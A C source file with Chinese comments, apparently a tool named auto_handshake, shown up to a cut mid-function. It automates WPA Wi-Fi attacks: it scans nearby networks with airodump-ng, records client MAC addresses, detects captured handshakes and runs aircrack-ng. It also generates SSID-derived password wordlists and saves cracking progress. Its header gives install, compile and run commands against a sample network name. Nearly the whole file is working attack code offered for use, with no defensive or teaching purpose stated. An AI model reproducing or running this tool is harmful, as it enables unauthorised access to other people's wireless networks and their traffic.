/* ============================================================
 * 模块：CSV 扫描结果解析 mkdir autohk   cd autohk
 *    sudo apt update
 *    sudo apt install -y aircrack-ng iw wireless-tools net-tools
 *    安装完成后，建议通过以下命令确认工具都已就位：
 *    which airodump-ng aireplay-ng aircrack-ng iw
 *    如果每个命令都返回了对应的路径（如 /usr/sbin/airodump-ng），说明环境已经准备就绪。
 *    sudo apt install -y gcc
 *    gcc -O2 -Wall -Wextra -std=gnu11 -D_GNU_SOURCE -Wno-stringop-truncation -Wno-format-truncation -o auto_handshake auto_handshake.c
 *    运行：sudo ./auto_handshake wlan1 30
 *    或：sudo ./auto_handshake wlan1 CMCC-gyHQ 15
 * ============================================================ */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <unistd.h>
#include <errno.h>
#include <ctype.h>
#include <signal.h>
#include <time.h>
#include <dirent.h>
#include <fcntl.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <ftw.h>
#include <glob.h>
#include <strings.h>

#define MAX_APS 256
#define MAX_CLIENTS_PER_AP 64
#define MAX_TARGET_CLIENTS 128
#define MAX_OWN_MACS 32
#define MAX_STAGES 128
#define CHUNK_DEFAULT 100000

typedef struct {
    char bssid[18];
    char essid[128];
    int channel;
    int power;
    int clients;
    int probes;
    char client_macs[MAX_CLIENTS_PER_AP][18];
    int n_client_macs;
} AP;

typedef struct {
    AP aps[MAX_APS];
    int n;
    int station_total;
    int station_with_bssid;
    int station_not_assoc;
} ApList;

typedef struct {
    char ssid[128];
    char bssid[18];
    int channel;
    char cap[512];
} Meta;

typedef struct {
    char name[128];
    char path[512];
    long lines;
} Stage;

typedef struct {
    char **items;
    size_t n, cap;
} StrList;

static FILE *g_log = NULL;
static volatile sig_atomic_t g_interrupted = 0;
static volatile sig_atomic_t g_current_child_pid = 0;
static volatile sig_atomic_t g_airodump_pid = 0;

static char own_macs[MAX_OWN_MACS][18];
static int n_own_macs = 0;

static char target_clients[MAX_TARGET_CLIENTS][18];
static int n_target_clients = 0;

static void log_printf(const char *fmt, ...) {
    va_list ap, ap2;
    va_start(ap, fmt);
    va_copy(ap2, ap);
    vprintf(fmt, ap);
    fflush(stdout);
    if (g_log) {
        vfprintf(g_log, fmt, ap2);
        fflush(g_log);
    }
    va_end(ap2);
    va_end(ap);
}

static void sig_handler(int sig) {
    (void)sig;
    g_interrupted = 1;
    if (g_current_child_pid > 0) kill((pid_t)g_current_child_pid, SIGINT);
    if (g_airodump_pid > 0) kill((pid_t)g_airodump_pid, SIGINT);
}

static int is_number(const char *s) {
    if (!s || !*s) return 0;
    for (; *s; s++) if (!isdigit((unsigned char)*s)) return 0;
    return 1;
}

static void get_timestamp(char *buf, size_t n) {
    time_t t = time(NULL);
    struct tm *tm = localtime(&t);
    strftime(buf, n, "%Y%m%d_%H%M%S", tm);
}

static void to_upper(char *s) {
    for (; *s; s++) *s = (char)toupper((unsigned char)*s);
}

static void trim_field(char *s) {
    if (!s) return;
    char *p = s;
    while (*p && (isspace((unsigned char)*p) || *p == '"')) p++;
    char *end = p + strlen(p);
    while (end > p && (isspace((unsigned char)end[-1]) || end[-1] == '"')) end--;
    *end = '\0';
    if (p != s) memmove(s, p, (size_t)(end - p + 1));
}

static int mkdir_p(const char *path) {
    char tmp[1024];
    snprintf(tmp, sizeof(tmp), "%s", path);
    size_t len = strlen(tmp);
    if (len == 0) return -1;
    if (tmp[len - 1] == '/') tmp[len - 1] = 0;
    for (char *p = tmp + 1; *p; p++) {
        if (*p == '/') {
            *p = 0;
            if (mkdir(tmp, 0755) < 0 && errno != EEXIST) return -1;
            *p = '/';
        }
    }
    if (mkdir(tmp, 0755) < 0 && errno != EEXIST) return -1;
    return 0;
}

static int rm_cb(const char *fpath, const struct stat *sb, int typeflag, struct FTW *ftwbuf) {
    (void)sb; (void)ftwbuf;
    if (typeflag == FTW_F || typeflag == FTW_SL) unlink(fpath);
    else if (typeflag == FTW_DP) rmdir(fpath);
    return 0;
}

static int remove_dir_recursive(const char *path) {
    return nftw(path, rm_cb, 64, FTW_DEPTH | FTW_PHYS);
}

static int file_nonempty(const char *path) {
    struct stat st;
    if (stat(path, &st) != 0) return 0;
    return st.st_size > 0;
}

static void copy_file(const char *src, const char *dst) {
    FILE *in = fopen(src, "rb");
    if (!in) return;
    FILE *out = fopen(dst, "wb");
    if (!out) { fclose(in); return; }
    char buf[8192];
    size_t n;
    while ((n = fread(buf, 1, sizeof(buf), in)) > 0) fwrite(buf, 1, n, out);
    fclose(in);
    fclose(out);
}

static void open_log(const char *session_dir) {
    char path[1024];
    snprintf(path, sizeof(path), "%s/run.log", session_dir);
    g_log = fopen(path, "a");
}

static int run_cmd_capture(char *const argv[], char **out, int print) {
    if (out) *out = NULL;
    int pfd[2];
    if (pipe(pfd) < 0) return -1;
    pid_t pid = fork();
    if (pid == 0) {
        close(pfd[0]);
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[1]);
        execvp(argv[0], argv);
        _exit(127);
    }
    close(pfd[1]);
    g_current_child_pid = (sig_atomic_t)pid;
    FILE *fp = fdopen(pfd[0], "r");
    char *capbuf = NULL;
    size_t caplen = 0;
    if (fp) {
        char line[4096];
        while (fgets(line, sizeof(line), fp)) {
            if (print) {
                fputs(line, stdout);
                fflush(stdout);
                if (g_log) { fputs(line, g_log); fflush(g_log); }
            }
            if (out) {
                size_t l = strlen(line);
                char *nb = realloc(capbuf, caplen + l + 1);
                if (nb) {
                    capbuf = nb;
                    memcpy(capbuf + caplen, line, l);
                    caplen += l;
                    capbuf[caplen] = 0;
                }
            }
        }
        fclose(fp);
    }
    int status = 0;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {}
    g_current_child_pid = 0;
    if (out) *out = capbuf;
    else free(capbuf);
    return WIFEXITED(status) ? WEXITSTATUS(status) : -1;
}

static int run_cmd_silent(char *const argv[]) {
    pid_t pid = fork();
    if (pid == 0) {
        int fd = open("/dev/null", O_RDWR);
        if (fd >= 0) {
            dup2(fd, STDIN_FILENO);
            dup2(fd, STDOUT_FILENO);
            dup2(fd, STDERR_FILENO);
            if (fd > 2) close(fd);
        }
        execvp(argv[0], argv);
        _exit(127);
    }
    g_current_child_pid = (sig_atomic_t)pid;
    int status = 0;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {}
    g_current_child_pid = 0;
    return WIFEXITED(status) ? WEXITSTATUS(status) : -1;
}

static pid_t start_airodump(const char *iface, const char *prefix,
                            const char *bssid, int channel, int csv_only) {
    pid_t pid = fork();
    if (pid == 0) {
        int fd = open("/dev/null", O_RDWR);
        if (fd >= 0) {
            dup2(fd, STDIN_FILENO);
            dup2(fd, STDOUT_FILENO);
            dup2(fd, STDERR_FILENO);
            if (fd > 2) close(fd);
        }
        if (bssid && channel > 0) {
            char chbuf[16];
            snprintf(chbuf, sizeof(chbuf), "%d", channel);
            if (csv_only) {
                execlp("airodump-ng", "airodump-ng",
                       "--bssid", bssid, "-c", chbuf,
                       "--output-format", "csv",
                       "--write-interval", "1", "-u", "1",
                       "-w", prefix, iface, (char *)NULL);
            } else {
                execlp("airodump-ng", "airodump-ng",
                       "--bssid", bssid, "-c", chbuf,
                       "--write-interval", "1", "-u", "1",
                       "-w", prefix, iface, (char *)NULL);
            }
        } else {
            execlp("airodump-ng", "airodump-ng",
                   "--band", "bg",
                   "--output-format", "csv",
                   "--write-interval", "1", "-u", "1",
                   "-w", prefix, iface, (char *)NULL);
        }
        _exit(127);
    }
    g_airodump_pid = (sig_atomic_t)pid;
    return pid;
}

static void stop_process(pid_t pid) {
    if (pid <= 0) return;
    kill(pid, SIGINT);
    for (int i = 0; i < 60; i++) {
        int status;
        pid_t r = waitpid(pid, &status, WNOHANG);
        if (r == pid) {
            if ((pid_t)g_airodump_pid == pid) g_airodump_pid = 0;
            return;
        }
        usleep(200000);
    }
    kill(pid, SIGTERM);
    int status;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {}
    if ((pid_t)g_airodump_pid == pid) g_airodump_pid = 0;
}

static int has_handshake(const char *bssid, const char *cap) {
    if (access(cap, F_OK) != 0) return 0;
    char *argv[] = {"aircrack-ng", (char *)cap, NULL};
    char *out = NULL;
    run_cmd_capture(argv, &out, 0);
    int found = 0;
    if (out) {
        char *save = NULL;
        char *line = strtok_r(out, "\n", &save);
        while (line) {
            if (strcasestr(line, bssid) && strcasestr(line, "handshake")) {
                // 必须解析括号里的握手数量，排除 "(0 handshake)"
                char *lp = strchr(line, '(');
                char *hs = strcasestr(line, "handshake");
                if (lp && hs && lp < hs) {
                    int num = atoi(lp + 1);
                    if (num > 0) {
                        found = 1;
                        break;
                    }
                } else if (!strstr(line, "0 handshake")) {
                    found = 1;
                    break;
                }
            }
            line = strtok_r(NULL, "\n", &save);
        }
        free(out);
    }
    return found;
}

static int run_aircrack(const char *dict, const char *bssid,
                        const char *cap, char *found_key, size_t key_size) {
    char *argv[] = {"aircrack-ng", "-w", (char *)dict, "-b", (char *)bssid, (char *)cap, NULL};
    int pfd[2];
    if (pipe(pfd) < 0) return 0;
    pid_t pid = fork();
    if (pid == 0) {
        close(pfd[0]);
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[1]);
        execvp(argv[0], argv);
        _exit(127);
    }
    close(pfd[1]);
    g_current_child_pid = (sig_atomic_t)pid;
    FILE *fp = fdopen(pfd[0], "r");
    int found = 0;
    if (fp) {
        char line[4096];
        while (fgets(line, sizeof(line), fp)) {
            fputs(line, stdout);
            fflush(stdout);
            if (g_log) { fputs(line, g_log); fflush(g_log); }
            if (!found && strstr(line, "KEY FOUND!")) {
                char *lb = strchr(line, '[');
                char *rb = lb ? strchr(lb, ']') : NULL;
                if (lb && rb && rb > lb + 2) {
                    size_t n = (size_t)(rb - lb - 2);
                    if (n >= key_size) n = key_size - 1;
                    memcpy(found_key, lb + 2, n);
                    found_key[n] = 0;
                    char *p = found_key;
                    while (*p == ' ') p++;
                    if (p != found_key) memmove(found_key, p, strlen(p) + 1);
                    char *e = found_key + strlen(found_key);
                    while (e > found_key && e[-1] == ' ') *--e = 0;
                    found = 1;
                } else {
                    strncpy(found_key, "(found)", key_size - 1);
                    found_key[key_size - 1] = 0;
                    found = 1;
                }
            }
        }
        fclose(fp);
    }
    int status = 0;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {}
    g_current_child_pid = 0;
    if (found) return 1;
    if (g_interrupted) return -1;
    return 0;
}

static int split_csv(char *line, char *fields[], int max_fields) {
    int n = 0;
    char *p = line;
    fields[n++] = p;
    while (*p && n < max_fields) {
        if (*p == ',') {
            *p = '\0';
            p++;
            fields[n++] = p;
        } else {
            p++;
        }
    }
    return n;
}

static AP *find_ap(ApList *list, const char *bssid) {
    for (int i = 0; i < list->n; i++) {
        if (strcasecmp(list->aps[i].bssid, bssid) == 0) return &list->aps[i];
    }
    return NULL;
}

static int parse_scan_csv(const char *path, ApList *list) {
    memset(list, 0, sizeof(*list));
    FILE *fp = fopen(path, "r");
    if (!fp) return -1;
    char *line = NULL;
    size_t cap = 0;
    ssize_t len;
    int mode = 0; // 0=AP, 1=STATION

    while ((len = getline(&line, &cap, fp)) >= 0) {
        while (len > 0 && (line[len - 1] == '\n' || line[len - 1] == '\r')) line[--len] = '\0';
        if (len == 0) continue;

        char *fields[64];
        int nf = split_csv(line, fields, 64);
        if (nf <= 0) continue;

        // 用大缓冲先复制再 trim，避免前导空格吃掉短 MAC 缓冲区的长度
        char f0[256];
        snprintf(f0, sizeof(f0), "%s", fields[0]);
        trim_field(f0);

        if (mode == 0) {
            if (strcmp(f0, "BSSID") == 0) continue;
            if (strcmp(f0, "Station MAC") == 0) { mode = 1; continue; }
            if (f0[0] == '\0') continue;
            if (nf < 14) continue;

            char privacy[128], essid_tmp[256], ch_tmp[64], pwr_tmp[64];
            snprintf(privacy, sizeof(privacy), "%s", fields[5]);
            trim_field(privacy);
            if (!strstr(privacy, "WPA")) continue;

            snprintf(essid_tmp, sizeof(essid_tmp), "%s", fields[13]);
            trim_field(essid_tmp);
            if (essid_tmp[0] == '\0' || strncmp(essid_tmp, "<length", 7) == 0) continue;

            if (list->n >= MAX_APS) continue;
            AP *ap = &list->aps[list->n++];
            memset(ap, 0, sizeof(*ap));

            snprintf(ch_tmp, sizeof(ch_tmp), "%s", fields[3]);
            trim_field(ch_tmp);
            snprintf(pwr_tmp, sizeof(pwr_tmp), "%s", fields[8]);
            trim_field(pwr_tmp);

            snprintf(ap->bssid, sizeof(ap->bssid), "%s", f0);
            to_upper(ap->bssid);

            snprintf(ap->essid, sizeof(ap->essid), "%s", essid_tmp);
            ap->channel = atoi(ch_tmp);
            ap->power = atoi(pwr_tmp);
        } else {
            if (strcmp(f0, "Station MAC") == 0) continue;
            if (f0[0] == '\0') continue;
            list->station_total++;

            char station_mac[256];
            snprintf(station_mac, sizeof(station_mac), "%s", f0);
            to_upper(station_mac);

            char ap_bssid_tmp[256] = "";
            if (nf > 5) {
                snprintf(ap_bssid_tmp, sizeof(ap_bssid_tmp), "%s", fields[5]);
                trim_field(ap_bssid_tmp);
            }
            to_upper(ap_bssid_tmp);

            if (ap_bssid_tmp[0] && strncmp(ap_bssid_tmp, "(NOT", 4) != 0) {
                list->station_with_bssid++;
                AP *ap = find_ap(list, ap_bssid_tmp);
                if (ap) {
                    ap->clients++;
                    if (strchr(station_mac, ':') && ap->n_client_macs < MAX_CLIENTS_PER_AP) {
                        int dup = 0;
                        for (int j = 0; j < ap->n_client_macs; j++) {
                            if (strcasecmp(ap->client_macs[j], station_mac) == 0) {
                                dup = 1;
                                break;
                            }
                        }
                        if (!dup) {
                            snprintf(ap->client_macs[ap->n_client_macs],
                                     sizeof(ap->client_macs[ap->n_client_macs]),
                                     "%s", station_mac);
                            ap->n_client_macs++;
                        }
                    }
                }
            } else {
                list->station_not_assoc++;
                char probed[512] = "";
                for (int k = 6; k < nf; k++) {
                    char tmp[128];
                    snprintf(tmp, sizeof(tmp), "%s", fields[k]);
                    trim_field(tmp);
                    if (tmp[0]) {
                        strncat(probed, tmp, sizeof(probed) - strlen(probed) - 1);
                        strncat(probed, ",", sizeof(probed) - strlen(probed) - 1);
                    }
                }
                for (int i = 0; i < list->n; i++) {
                    if (list->aps[i].essid[0] && strstr(probed, list->aps[i].essid)) {
                        list->aps[i].probes++;
                    }
                }
            }
        }
    }
    free(line);
    fclose(fp);
    return 0;
}

static void load_meta(const char *session, Meta *m) {
    memset(m, 0, sizeof(*m));
    char path[1024];
    snprintf(path, sizeof(path), "%s/meta.env", session);
    FILE *fp = fopen(path, "r");
    if (!fp) return;
    char line[1024];
    while (fgets(line, sizeof(line), fp)) {
        char *nl = strchr(line, '\n');
        if (nl) *nl = 0;
        char *eq = strchr(line, '=');
        if (!eq) continue;
        *eq = 0;
        char *val = eq + 1;
        if (strcmp(line, "BEST_SSID") == 0) strncpy(m->ssid, val, sizeof(m->ssid) - 1);
        else if (strcmp(line, "BEST_BSSID") == 0) strncpy(m->bssid, val, sizeof(m->bssid) - 1);
        else if (strcmp(line, "BEST_CHANNEL") == 0) m->channel = atoi(val);
        else if (strcmp(line, "CAP_FILE") == 0) strncpy(m->cap, val, sizeof(m->cap) - 1);
    }
    fclose(fp);
}

static void save_meta(const char *session, const char *ssid,
                      const char *bssid, int channel, const char *cap) {
    char path[1024];
    snprintf(path, sizeof(path), "%s/meta.env", session);
    FILE *fp = fopen(path, "w");
    if (!fp) return;
    fprintf(fp, "BEST_SSID=%s\n", ssid ? ssid : "");
    fprintf(fp, "BEST_BSSID=%s\n", bssid ? bssid : "");
    fprintf(fp, "BEST_CHANNEL=%d\n", channel);
    fprintf(fp, "CAP_FILE=%s\n", cap ? cap : "");
    fclose(fp);
}

static int find_handshake_cap(const char *session, const char *bssid, char *cap_out, size_t cap_size) {
    Meta m;
    load_meta(session, &m);
    const char *check_bssid = (m.bssid[0] ? m.bssid : bssid);
    if (m.cap[0] && access(m.cap, F_OK) == 0 && has_handshake(check_bssid, m.cap)) {
        strncpy(cap_out, m.cap, cap_size - 1);
        cap_out[cap_size - 1] = 0;
        return 1;
    }
    DIR *d = opendir(session);
    if (!d) return 0;
    struct dirent *de;
    while ((de = readdir(d))) {
        if (strncmp(de->d_name, "capture", 7) != 0 && strncmp(de->d_name, "handshake", 9) != 0) continue;
        size_t l = strlen(de->d_name);
        if (l < 4 || strcmp(de->d_name + l - 4, ".cap") != 0) continue;
        char path[1024];
        snprintf(path, sizeof(path), "%s/%s", session, de->d_name);
        if (has_handshake(check_bssid, path)) {
            strncpy(cap_out, path, cap_size - 1);
            cap_out[cap_size - 1] = 0;
            closedir(d);
            return 1;
        }
    }
    closedir(d);
    return 0;
}

static int list_saved_sessions(char sessions[][512], int max) {
    int n = 0;
    DIR *d = opendir("wps_pp/sessions");
    if (!d) return 0;
    struct dirent *de;
    while ((de = readdir(d)) && n < max) {
        if (de->d_name[0] == '.') continue;
        char dir[1024];
        snprintf(dir, sizeof(dir), "wps_pp/sessions/%s", de->d_name);
        struct stat st;
        if (stat(dir, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
        char keep[1024];
        snprintf(keep, sizeof(keep), "%s/.keep", dir);
        if (access(keep, F_OK) == 0) {
            strncpy(sessions[n], dir, 511);
            sessions[n][511] = 0;
            n++;
        }
    }
    closedir(d);
    return n;
}

static int choose_resume_session(char *resume_dir, size_t size) {
    char sessions[64][512];
    for (;;) {
        int n = list_saved_sessions(sessions, 64);
        if (n == 0) return 0;
        printf("\n========== 已保存的 SSID 会话 ==========\n");
        for (int i = 0; i < n; i++) {
            Meta m;
            load_meta(sessions[i], &m);
            char pw[1024];
            snprintf(pw, sizeof(pw), "%s/cracked_password.txt", sessions[i]);
            const char *pws = file_nonempty(pw) ? "已找到密码" : "未破解";
            char hcap[1024];
            const char *hss = find_handshake_cap(sessions[i], m.bssid, hcap, sizeof(hcap)) ? "已有握手" : "无握手";
            printf("  %d) %s [%s] %s / %s\n", i + 1, m.ssid, m.bssid, hss, pws);
        }
        printf("  n) 新扫描\n");
        printf("  d<序号>) 删除已保存会话（例: d1）\n");
        printf("  q) 退出\n");
        printf("请选择: ");
        fflush(stdout);
        char buf[128];
        if (!fgets(buf, sizeof(buf), stdin)) return -1;
        char *nl = strchr(buf, '\n'); if (nl) *nl = 0;
        if (strcmp(buf, "q") == 0 || strcmp(buf, "Q") == 0) return -1;
        if (strcmp(buf, "n") == 0 || strcmp(buf, "N") == 0) return 0;
        if (buf[0] == 'd' || buf[0] == 'D') {
            int idx = atoi(buf + 1);
            if (idx >= 1 && idx <= n) {
                printf("[*] 删除已保存会话: %s\n", sessions[idx - 1]);
                remove_dir_recursive(sessions[idx - 1]);
                continue;
            } else {
                printf("[!] 无效删除序号\n");
                continue;
            }
        }
        int idx = atoi(buf);
        if (idx >= 1 && idx <= n) {
            strncpy(resume_dir, sessions[idx - 1], size - 1);
            resume_dir[size - 1] = 0;
            return 1;
        }
        printf("[!] 无效选择\n");
    }
}

static int find_saved_session_for_ssid(const char *target, char *out, size_t size) {
    DIR *d = opendir("wps_pp/sessions");
    if (!d) return 0;
    struct dirent *de;
    while ((de = readdir(d))) {
        if (de->d_name[0] == '.') continue;
        char dir[1024];
        snprintf(dir, sizeof(dir), "wps_pp/sessions/%s", de->d_name);
        char keep[1024];
        snprintf(keep, sizeof(keep), "%s/.keep", dir);
        if (access(keep, F_OK) != 0) continue;
        Meta m;
        load_meta(dir, &m);
        if (m.ssid[0] && (strcmp(m.ssid, target) == 0 || strstr(m.ssid, target))) {
            strncpy(out, dir, size - 1);
            out[size - 1] = 0;
            closedir(d);
            return 1;
        }
    }
    closedir(d);
    return 0;
}

static void cleanup_unsaved(void) {
    DIR *d = opendir("wps_pp/sessions");
    if (d) {
        struct dirent *de;
        while ((de = readdir(d))) {
            if (de->d_name[0] == '.') continue;
            char path[1024];
            snprintf(path, sizeof(path), "wps_pp/sessions/%s", de->d_name);
            struct stat st;
            if (stat(path, &st) != 0) continue;
            if (S_ISDIR(st.st_mode)) {
                char keep[1024];
                snprintf(keep, sizeof(keep), "%s/.keep", path);
                if (access(keep, F_OK) != 0) {
                    printf("[清理] 删除未保存的会话: %s\n", de->d_name);
                    remove_dir_recursive(path);
                }
            } else if (strncmp(de->d_name, "_scan_", 6) == 0) {
                unlink(path);
            }
        }
        closedir(d);
    }

    const char *patterns[] = {
        "wps_pp/scan_*", "wps_pp/rescan_*", "wps_pp/capture_*",
        "wps_pp/ap_list_*", "wps_pp/run_*.log", "wps_pp/crack_stage_*.log",
        NULL
    };
    for (int i = 0; patterns[i]; i++) {
        glob_t gl;
        if (glob(patterns[i], 0, NULL, &gl) == 0) {
            for (size_t j = 0; j < gl.gl_pathc; j++) unlink(gl.gl_pathv[j]);
            globfree(&gl);
        }
    }
    remove_dir_recursive("wps_pp/gen_dict");
}

static void get_own_macs(const char *mon_iface) {
    n_own_macs = 0;
    DIR *d = opendir("/sys/class/net");
    if (!d) return;
    struct dirent *de;
    while ((de = readdir(d)) && n_own_macs < MAX_OWN_MACS) {
        if (de->d_name[0] == '.') continue;
        if (strcmp(de->d_name, mon_iface) == 0) continue;
        char path[512];
        snprintf(path, sizeof(path), "/sys/class/net/%s/address", de->d_name);
        FILE *fp = fopen(path, "r");
        if (!fp) continue;
        char mac[64];
        if (fgets(mac, sizeof(mac), fp)) {
            char *nl = strchr(mac, '\n'); if (nl) *nl = 0;
            if (strlen(mac) == 17) {
                to_upper(mac);
                strncpy(own_macs[n_own_macs], mac, 17);
                own_macs[n_own_macs][17] = 0;
                n_own_macs++;
            }
        }
        fclose(fp);
    }
    closedir(d);
}

static int is_own_mac(const char *mac) {
    for (int i = 0; i < n_own_macs; i++) {
        if (strcasecmp(own_macs[i], mac) == 0) return 1;
    }
    return 0;
}

static void reset_target_clients(void) {
    n_target_clients = 0;
}

static void add_target_client(const char *mac) {
    if (!mac || strlen(mac) != 17) return;
    for (int i = 0; i < n_target_clients; i++) {
        if (strcasecmp(target_clients[i], mac) == 0) return;
    }
    if (n_target_clients < MAX_TARGET_CLIENTS) {
        strncpy(target_clients[n_target_clients], mac, 17);
        target_clients[n_target_clients][17] = 0;
        n_target_clients++;
    }
}

static void safe_ssid(const char *ssid, char *out, size_t n) {
    size_t j = 0;
    for (size_t i = 0; ssid[i] && j + 1 < n && j < 40; i++) {
        unsigned char c = (unsigned char)ssid[i];
        if (isalnum(c) || c == '.' || c == '_' || c == '-') out[j++] = (char)c;
        else out[j++] = '_';
    }
    out[j] = 0;
    if (j == 0) snprintf(out, n, "unknown");
}

static void bssid_safe(const char *bssid, char *out, size_t n) {
    size_t j = 0;
    for (size_t i = 0; bssid[i] && j + 1 < n; i++) {
        out[j++] = (bssid[i] == ':') ? '_' : bssid[i];
    }
    out[j] = 0;
}

static void make_session_dir(const char *ssid, const char *bssid, const char *ts, char *out, size_t n) {
    char safe[64], bs[32];
    safe_ssid(ssid, safe, sizeof(safe));
    bssid_safe(bssid, bs, sizeof(bs));
    char base[1024];
    snprintf(base, sizeof(base), "wps_pp/sessions/%s_%s", bs, safe);
    if (access(base, F_OK) == 0) {
        snprintf(out, n, "%s_%s", base, ts);
    } else {
        snprintf(out, n, "%s", base);
    }
}

static long count_lines(const char *path) {
    FILE *fp = fopen(path, "r");
    if (!fp) return 0;
    long n = 0;
    int c, last = 0;
    while ((c = fgetc(fp)) != EOF) {
        if (c == '\n') n++;
        last = c;
    }
    if (last != 0 && last != '\n') n++;
    fclose(fp);
    return n;
}

static void sl_add(StrList *sl, const char *s) {
    if (!s) return;
    size_t len = strlen(s);
    if (len < 8 || len > 63) return;
    for (size_t i = 0; i < len; i++) if (isspace((unsigned char)s[i])) return;
    if (sl->n == sl->cap) {
        sl->cap = sl->cap ? sl->cap * 2 : 1024;
        sl->items = realloc(sl->items, sl->cap * sizeof(char *));
    }
    sl->items[sl->n++] = strdup(s);
}

static void str_lower(const char *src, char *dst, size_t n) {
    size_t i;
    for (i = 0; src[i] && i + 1 < n; i++) dst[i] = (char)tolower((unsigned char)src[i]);
    dst[i] = 0;
}

static void str_upper(const char *src, char *dst, size_t n) {
    size_t i;
    for (i = 0; src[i] && i + 1 < n; i++) dst[i] = (char)toupper((unsigned char)src[i]);
    dst[i] = 0;
}

static void str_capfirst(const char *src, char *dst, size_t n) {
    size_t i;
    for (i = 0; src[i] && i + 1 < n; i++) dst[i] = src[i];
    dst[i] = 0;
    if (dst[0]) dst[0] = (char)toupper((unsigned char)dst[0]);
}

static void add_variants(StrList *sl, const char *s) {
    char buf[256];
    sl_add(sl, s);
    str_lower(s, buf, sizeof(buf)); sl_add(sl, buf);
    str_upper(s, buf, sizeof(buf)); sl_add(sl, buf);
    str_capfirst(s, buf, sizeof(buf)); sl_add(sl, buf);
}

static int cmp_str(const void *a, const void *b) {
    return strcmp(*(char *const *)a, *(char *const *)b);
}

static long generate_ssid_candidates(const char *ssid, const char *out_path) {
    StrList sl = {0};
    const char *nums[] = {
        "123","1234","12345","123456","1234567","12345678",
        "888","8888","88888","888888","666","6666","66666",
        "000","0000","00000","111","1111","11111",
        "520","520520","1314","1314520","5201314",
        "2018","2019","2020","2021","2022","2023","2024","2025","2026",
        "10086","10010","123456789","00000000","11111111","88888888","66666666",
        "654321","987654","123123","666888","888666","168","168168","518","518518","886","886886",
        "7758258","1943","9944", NULL
    };
    const char *small_nums[] = {"123","888","666","520","1314","1234","8888","6666","0000","123456", NULL};
    const char *syms[] = {"!","@","#",".","_","-", NULL};
    const char *prefixes[] = {"wifi","home","router", NULL};
    const char *pnums[] = {"123","888","666","1234","8888","6666", NULL};

    char core[256];
    size_t ci = 0;
    for (size_t i = 0; ssid[i] && ci + 1 < sizeof(core); i++) {
        if (isalnum((unsigned char)ssid[i])) core[ci++] = ssid[i];
    }
    core[ci] = 0;

    add_variants(&sl, ssid);
    if (core[0] && strcmp(core, ssid) != 0) add_variants(&sl, core);

    char tmp[256];
    strncpy(tmp, ssid, sizeof(tmp) - 1);
    tmp[sizeof(tmp) - 1] = 0;
    char *save = NULL;
    char *tok = strtok_r(tmp, "+-_. @!", &save);
    while (tok) {
        add_variants(&sl, tok);
        for (int i = 0; small_nums[i]; i++) {
            char b[256];
            snprintf(b, sizeof(b), "%s%s", tok, small_nums[i]);
            sl_add(&sl, b);
        }
        tok = strtok_r(NULL, "+-_. @!", &save);
    }

    for (int i = 0; nums[i]; i++) {
        char b[256];
        snprintf(b, sizeof(b), "%s%s", ssid, nums[i]);
        sl_add(&sl, b);
        if (core[0]) {
            snprintf(b, sizeof(b), "%s%s", core, nums[i]);
            sl_add(&sl, b);
            char cl[256];
            str_lower(core, cl, sizeof(cl));
            snprintf(b, sizeof(b), "%s%s", cl, nums[i]);
            sl_add(&sl, b);
        }
    }

    for (int i = 0; small_nums[i]; i++) {
        char b[256];
        snprintf(b, sizeof(b), "%s%s", small_nums[i], ssid);
        sl_add(&sl, b);
    }

    for (int i = 0; syms[i]; i++) {
        char b[256];
        snprintf(b, sizeof(b), "%s%s", ssid, syms[i]);
        sl_add(&sl, b);
    }

    for (int i = 0; prefixes[i]; i++) {
        char b[256];
        snprintf(b, sizeof(b), "%s%s", prefixes[i], core);
        sl_add(&sl, b);
        for (int j = 0; pnums[j]; j++) {
            snprintf(b, sizeof(b), "%s%s%s", prefixes[i], core, pnums[j]);
            sl_add(&sl, b);
        }
    }

    char leet[256];
    size_t li = 0;
    for (size_t i = 0; core[i] && li + 1 < sizeof(leet); i++) {
        char c = core[i];
        char lc = (char)tolower((unsigned char)c);
        if (lc == 'a') leet[li++] = '4';
        else if (lc == 'e') leet[li++] = '3';
        else if (lc == 'i') leet[li++] = '1';
        else if (lc == 'o') leet[li++] = '0';
        else if (lc == 's') leet[li++] = '5';
        else leet[li++] = c;
    }
    leet[li] = 0;
    if (leet[0] && strcmp(leet, core) != 0) {
        sl_add(&sl, leet);
        for (int i = 0; small_nums[i]; i++) {
            char b[256];
            snprintf(b, sizeof(b), "%s%s", leet, small_nums[i]);
            sl_add(&sl, b);
        }
    }

    if (core[0]) {
        char b[256];
        snprintf(b, sizeof(b), "%s%s", core, core);
        sl_add(&sl, b);
        snprintf(b, sizeof(b), "%s123", core);
        sl_add(&sl, b);
    }

    if (sl.n == 0) {
        FILE *fp = fopen(out_path, "w");
        if (fp) fclose(fp);
        return 0;
    }
    qsort(sl.items, sl.n, sizeof(char *), cmp_str);

    FILE *fp = fopen(out_path, "w");
    if (!fp) {
        for (size_t i = 0; i < sl.n; i++) free(sl.items[i]);
        free(sl.items);
        return -1;
    }
    long count = 0;
    for (size_t i = 0; i < sl.n; i++) {
        if (i == 0 || strcmp(sl.items[i], sl.items[i - 1]) != 0) {
            fprintf(fp, "%s\n", sl.items[i]);
            count++;
        }
    }
    fclose(fp);
    for (size_t i = 0; i < sl.n; i++) free(sl.items[i]);
    free(sl.items);
    return count;
}

static void save_progress(const char *session, const char *dict, long offset, int done) {
    char path[1024];
    snprintf(path, sizeof(path), "%s/crack_progress.state", session);
    FILE *fp = fopen(path, "w");
    if (!fp) return;
    fprintf(fp, "STATE_DICT_PATH=%s\n", dict ? dict : "");
    fprintf(fp, "STATE_OFFSET=%ld\n", offset);
    fprintf(fp, "STATE_DONE=%d\n", done);
    fclose(fp);
}

static void load_progress(const char *session, char *dict, size_t dsize, long *offset, int *done) {
    dict[0] = 0;
    *offset = 0;
    *done = 0;
    char path[1024];
    snprintf(path, sizeof(path), "%s/crack_progress.state", session);
    FILE *fp = fopen(path, "r");
    if (!fp) return;
    char line[1024];
    while (fgets(line, sizeof(line), fp)) {
        char *nl = strchr(line, '\n'); if (nl) *nl = 0;
